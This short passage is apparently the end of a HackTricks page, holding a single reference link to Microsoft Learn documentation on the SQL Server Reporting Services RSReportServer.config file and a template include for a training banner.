- [15] [Microsoft Learn - File di configurazione RSReportServer.config](https://learn.microsoft.com/en-us/sql/reporting-services/report-server/rsreportserver-config-configuration-file?view=sql-server-ver17)

{{#include ../../banners/hacktricks-training.md}}
